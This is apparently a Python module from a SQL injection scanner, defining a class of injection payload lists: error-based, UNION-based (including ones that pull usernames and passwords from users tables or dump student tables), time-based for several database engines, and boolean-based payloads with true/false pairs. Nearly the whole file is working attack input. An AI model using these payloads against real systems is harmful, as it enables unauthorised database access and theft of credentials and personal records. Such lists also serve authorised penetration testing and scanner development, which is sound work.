# sqli/sqli_payloads.py

class SQLiPayloads:
    def __init__(self):
        self.error_based = [
            "'",
            "\"",
            "' OR '1'='1",
            "\" OR \"1\"=\"1",
            "' AND 1=1--",
            "' AND 1=2--",
            "1' ORDER BY 1--",
            "1' ORDER BY 5--",
            "1' ORDER BY 10--",
            "1' ORDER BY 20--",
            "' OR 1=1#",
            "' OR 1=1/*",
            "' OR 'x'='x",
            "' OR 'a'='a",
            "') OR ('1'='1",
            "') OR ('x'='x",
            "' OR 1=1 LIMIT 1--",
            "' UNION SELECT NULL--",
            "admin'--",
            "admin'/*",
            "' OR '1",
            "' OR 1=1--",
            "' OR 1=1#",
            "' OR 1=1/*",
            "' OR '1'='1'--",
            "' OR '1'='1'#",
            "' OR '1'='1'/*",
            "') OR ('1'='1'--",
            "') OR ('1'='1'#",
            "') OR ('1'='1'/*",
            "' OR 1=1 LIMIT 1--",
            "' OR 1=1 LIMIT 1#",
            "' OR 1=1 LIMIT 1/*",
            "1' AND '1'='1",
            "1' AND '1'='2",
            "1' AND 1=1",
            "1' AND 1=2",
            "1' AND 'a'='a",
            "1' AND 'a'='b",
        ]

        self.union_based = [
            "' UNION SELECT NULL--",
            "' UNION SELECT 1,2,3--",
            "') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14--",
            "') UNION SELECT 1,2,3,4,5,6,7,8,9,10--",
            "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14--",
            "') UNION SELECT 1--",
            "') UNION SELECT 1,2--",
            "') UNION SELECT 1,2,3--",
            "') UNION SELECT 1,2,3,4,5--",
            "' UNION SELECT username, password FROM users--",
            # student 관련 페이로드
            "%' UNION SELECT * FROM student--",
            "%' UNION SELECT * FROM students--",
            "%' union select * from student -- %",
            "' UNION SELECT * FROM student--",
            "' UNION SELECT * FROM students--",
            "') UNION SELECT * FROM student--",
            "') UNION SELECT * FROM students--",
            "abc%' UNION SELECT * FROM student--",
            "abc%' union select * from student -- %",
            "abc%' UNION SELECT 1,2,3--",
            "abc%' UNION SELECT NULL--",
            # 다양한 테이블명
            "' UNION SELECT * FROM users--",
            "' UNION SELECT * FROM admin--",
            "' UNION SELECT * FROM accounts--",
            "' UNION SELECT * FROM members--",
            "' UNION SELECT * FROM customers--",
            "' UNION SELECT * FROM products--",
            "' UNION SELECT * FROM orders--",
            # 다양한 컬럼명
            "' UNION SELECT id, name FROM student--",
            "' UNION SELECT id, name, email FROM student--",
            "' UNION SELECT id, username, password FROM users--",
            "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20--",
            # NULL 조합
            "' UNION SELECT NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL,NULL--",
            "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
            # 숫자 조합 확장
            "' UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20,21,22,23,24,25--",
            "') UNION SELECT 1,2,3,4,5,6,7,8,9,10,11,12,13,14,15,16,17,18,19,20--",
            # 문자열 조합
            "' UNION SELECT 'a','b','c'--",
            "' UNION SELECT 'test','test','test'--",
            # 혼합
            "' UNION SELECT 1,'test',NULL--",
            "' UNION SELECT 1,2,'test',NULL--",
        ]

        self.time_based = [
            "' AND SLEEP(5)--",
            "\" AND SLEEP(5)--",
            "') AND SLEEP(5)--",
            "\") AND SLEEP(5)--",
            "'; WAITFOR DELAY '00:00:05'--",
            "') OR SLEEP(5)--",
            "' OR SLEEP(5)--",
            # 다양한 시간 지연
            "' AND SLEEP(3)--",
            "' AND SLEEP(10)--",
            "') AND SLEEP(5)--",
            "\") AND SLEEP(5)--",
            # PostgreSQL
            "'; SELECT pg_sleep(5)--",
            "') AND pg_sleep(5)--",
            # MySQL
            "' AND BENCHMARK(5000000,MD5(1))--",
            "') AND BENCHMARK(5000000,MD5(1))--",
            # MSSQL
            "'; WAITFOR DELAY '00:00:03'--",
            "'; WAITFOR DELAY '00:00:10'--",
            # Oracle
            "' AND DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),5)--",
            "') AND DBMS_PIPE.RECEIVE_MESSAGE(CHR(65),5)--",
            # SQLite
            "' AND (SELECT COUNT(*) FROM sqlite_master)--",
            # 조건부 시간 지연
            "' AND IF(1=1,SLEEP(5),0)--",
            "') AND IF(1=1,SLEEP(5),0)--",
            "' AND CASE WHEN 1=1 THEN SLEEP(5) ELSE 0 END--",
        ]

        self.boolean_based = [
            "' AND 1=1--",
            "' AND 1=2--",
            "\" AND 1=1--",
            "\" AND 1=2--",
            "1=1",
            "1=2",
            "' OR 1=1",
            "' OR 1=2",
            " OR 1=1",
            " OR 1=2",
            " AND 1=1",
            " AND 1=2",
            # 추가 Boolean 페이로드
            "' AND '1'='1",
            "' AND '1'='2",
            "' AND 'a'='a",
            "' AND 'a'='b",
            "') AND ('1'='1",
            "') AND ('1'='2",
            "' OR '1'='1",
            "' OR '1'='2",
            "') OR ('1'='1",
            "') OR ('1'='2",
            "' AND 1=1#",
            "' AND 1=2#",
            "' OR 1=1#",
            "' OR 1=2#",
            "' AND 1=1/*",
            "' AND 1=2/*",
            "' OR 1=1/*",
            "' OR 1=2/*",
            " AND '1'='1",
            " AND '1'='2",
            " OR '1'='1",
            " OR '1'='2",
        ]

    def get_all(self):
        return self.error_based + self.union_based + self.time_based + self.boolean_based
    
    def get_boolean_pairs(self):
        """Boolean-based SQL Injection 페이로드 쌍 반환"""
        return [
            ("1=1", "1=2"),
            ("' OR 1=1", "' OR 1=2"),
            (" OR 1=1", " OR 1=2"),
            ("' AND 1=1--", "' AND 1=2--"),
            ("') OR 1=1--", "') OR 1=2--"),  # 괄호 포함
            ("') AND 1=1--", "') AND 1=2--"),  # 괄호 포함
            ("\" OR 1=1", "\" OR 1=2"),
            ("\" AND 1=1--", "\" AND 1=2--"),
            # 추가 Boolean 쌍
            ("' AND '1'='1", "' AND '1'='2"),
            ("' AND 'a'='a", "' AND 'a'='b"),
            ("') AND ('1'='1", "') AND ('1'='2"),
            ("' OR '1'='1", "' OR '1'='2"),
            ("') OR ('1'='1", "') OR ('1'='2"),
            ("' AND 1=1#", "' AND 1=2#"),
            ("' OR 1=1#", "' OR 1=2#"),
            ("' AND 1=1/*", "' AND 1=2/*"),
            ("' OR 1=1/*", "' OR 1=2/*"),
            (" AND '1'='1", " AND '1'='2"),
            (" OR '1'='1", " OR '1'='2"),
            ("\" AND '1'='1", "\" AND '1'='2"),
            ("\" OR '1'='1", "\" OR '1'='2"),
        ]

